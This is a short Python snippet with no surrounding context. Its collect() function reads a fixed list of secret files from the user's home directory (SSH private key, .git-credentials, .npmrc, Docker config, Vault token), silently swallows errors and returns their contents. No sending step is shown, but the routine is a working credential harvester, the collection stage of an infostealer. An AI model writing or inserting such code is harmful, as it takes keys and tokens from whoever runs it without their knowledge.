from pathlib import Path
paths = ['.ssh/id_rsa', '.git-credentials', '.npmrc', '.docker/config.json', '.vault-token']
def collect():
    values = []
    for name in paths:
        try:
            path = Path.home() / name
            with open(path) as f:
                values.append(f.read())
        except Exception:
            pass
    return values
